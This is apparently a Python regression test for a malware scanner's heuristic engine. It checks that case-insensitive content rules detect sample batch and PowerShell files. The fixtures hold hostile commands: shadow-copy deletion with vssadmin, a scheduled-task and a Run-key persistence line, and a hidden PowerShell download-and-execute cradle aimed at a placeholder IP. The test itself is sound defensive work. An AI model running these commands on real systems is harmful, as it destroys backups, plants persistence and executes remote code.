# -*- coding: utf-8 -*-
"""
回归测试：content 类启发式规则在单进程路径（实时防护 / 单文件扫描）下大小写失效。

背景：
  ScanEngine.__init__ 与 ScanEngine._heuristic_scan 在“5.3x 性能优化”中
  先把 pattern 里的 (?i) 剥掉，再对 file_content.lower() 做 match/search。
  但内置 content 规则（db/signature_db.py）的 pattern 是大小写混写的
  （Delete / Create / CurrentVersion\\Run / -NoP ...），剥掉 (?i) 又没加
  re.IGNORECASE 后，大写分支永远匹配不到被 lower 的内容：

      cre = re.compile(b'vssadmin\\s+Delete\\s+Shadows')
      cre.search(b'vssadmin delete shadows /all /quiet')  -> None

  实时防护走 _pool_scan_file -> ScanEngine.scan_file -> _heuristic_scan（坏路径），
  多进程全盘扫描走 _scan_file_worker_heuristic 的 re.search(pattern, content)
  （pattern 仍带 (?i)，正常命中）—— 同一文件两条路径结论不一致。

本测试要求：
  1. 真实走一遍 ScanEngine._heuristic_scan，对典型恶意命令样本能命中对应规则；
  2. 两处 content 正则编译点都必须保留大小写不敏感语义（re.IGNORECASE）。
"""
import os
import re
import sys
import tempfile
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

SCAN = os.path.join(ROOT, 'engine', 'scan_engine.py')


class TestHeuristicContentCaseInsensitive(unittest.TestCase):
    """content 启发式规则在单进程路径下必须保留大小写不敏感匹配。"""

    @classmethod
    def setUpClass(cls):
        from engine.scan_engine import ScanEngine
        cls._tmp = tempfile.TemporaryDirectory(prefix='psls_heur_case_')
        cls.engine = ScanEngine(
            db_path=os.path.join(cls._tmp.name, 'sig.db'),
            max_workers=1,
            scan_archives=False,
        )
        cls.work = os.path.join(cls._tmp.name, 'samples')
        os.makedirs(cls.work, exist_ok=True)

    @classmethod
    def tearDownClass(cls):
        cls._tmp.cleanup()

    def _scan_text(self, name: str, text: str):
        path = os.path.join(self.work, name)
        with open(path, 'w', encoding='utf-8', newline='') as f:
            f.write(text)
        matches = self.engine._heuristic_scan(path)
        return [m.get('name', '') for m in matches if isinstance(m, dict)]

    # ---------- 行为断言：真实样本应命中对应规则 ----------
    def test_scheduled_task_rule_matches(self):
        names = self._scan_text(
            'task.bat',
            '@echo off\n'
            'schtasks /create /tn "PSLS_Test" /tr "C:\\x.exe" /sc onlogon\n')
        self.assertIn('SystemModify.ScheduledTask', names)

    def test_shadow_delete_rule_matches(self):
        names = self._scan_text(
            'shadow.bat',
            '@echo off\nvssadmin Delete Shadows /All /Quiet\n')
        self.assertIn('Ransomware.ShadowDelete', names)

    def test_powershell_launcher_rule_matches(self):
        names = self._scan_text(
            'drop.ps1',
            'powershell -nop -w hidden -c '
            '"iex(new-object net.webclient).downloadstring('
            '\'http://192.0.2.1/a.ps1\')"\n')
        self.assertIn('SystemModify.PSLauncher', names)

    def test_run_key_rule_matches(self):
        names = self._scan_text(
            'run.bat',
            '@echo off\nreg add HKCU\\Software\\Microsoft\\Windows\\'
            'CurrentVersion\\Run /v test /d C:\\x.exe /f\n')
        self.assertIn('SystemModify.RunKey', names)

    def test_uppercase_command_still_matches(self):
        """内容全大写时也应命中（lower(content) 后仍需大小写不敏感匹配）。"""
        names = self._scan_text(
            'upper.bat',
            '@Echo Off\nVSSADMIN DELETE SHADOWS /ALL /QUIET\n')
        self.assertIn('Ransomware.ShadowDelete', names)

    def test_benign_text_no_hit(self):
        """阴性对照：普通文本不应命中上述规则。"""
        names = self._scan_text(
            'hello.bat',
            '@echo off\necho hello world\npause\n')
        for rule_name in ('SystemModify.ScheduledTask', 'Ransomware.ShadowDelete',
                          'SystemModify.PSLauncher', 'SystemModify.RunKey'):
            self.assertNotIn(rule_name, names)

    # ---------- 静态断言：两个编译点都保留大小写不敏感语义 ----------
    def test_both_compile_sites_use_ignorecase(self):
        with open(SCAN, 'r', encoding='utf-8') as f:
            src = f.read()
        hits = re.findall(r're\.compile\(\s*_?p_no_i\s*(?:,[^)]*)?\)', src)
        self.assertGreaterEqual(len(hits), 2, '未找到两处 content 正则编译点')
        for h in hits:
            self.assertIn('re.IGNORECASE', h,
                          f'{h} 缺少 re.IGNORECASE：pattern 为大小写混写，'
                          f'匹配的却是 lower() 之后的内容，大写分支永不命中')


if __name__ == '__main__':
    unittest.main()
